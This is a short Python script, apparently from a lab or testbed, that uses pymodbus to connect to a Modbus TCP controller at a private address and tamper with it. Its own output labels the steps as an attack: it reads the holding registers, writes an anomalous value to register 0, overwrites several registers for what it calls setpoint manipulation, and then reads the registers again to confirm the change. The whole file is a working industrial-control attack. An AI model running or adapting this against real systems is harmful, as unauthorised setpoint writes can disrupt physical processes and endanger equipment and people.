from pymodbus.client import ModbusTcpClient
import time

client = ModbusTcpClient('192.168.95.2', port=502)
client.connect()

print('--- Reading current holding register values (before attack) ---')
before = client.read_holding_registers(address=0, count=10, device_id=247)
print('Before:', before.registers if not before.isError() else before)

print('--- Writing anomalous value to holding register 0 ---')
write_result = client.write_register(address=0, value=9999, device_id=247)
if write_result.isError():
    print('Write Error:', write_result)
else:
    print('Write succeeded')

time.sleep(0.5)

print('--- Reading holding register values (after attack) ---')
after = client.read_holding_registers(address=0, count=10, device_id=247)
print('After:', after.registers if not after.isError() else after)

print('--- Writing to multiple registers (setpoint manipulation) ---')
write_multi = client.write_registers(address=0, values=[1111, 2222, 3333], device_id=247)
if write_multi.isError():
    print('Write Multi Error:', write_multi)
else:
    print('Write multiple succeeded')

time.sleep(0.5)

final = client.read_holding_registers(address=0, count=10, device_id=247)
print('Final:', final.registers if not final.isError() else final)

client.close()
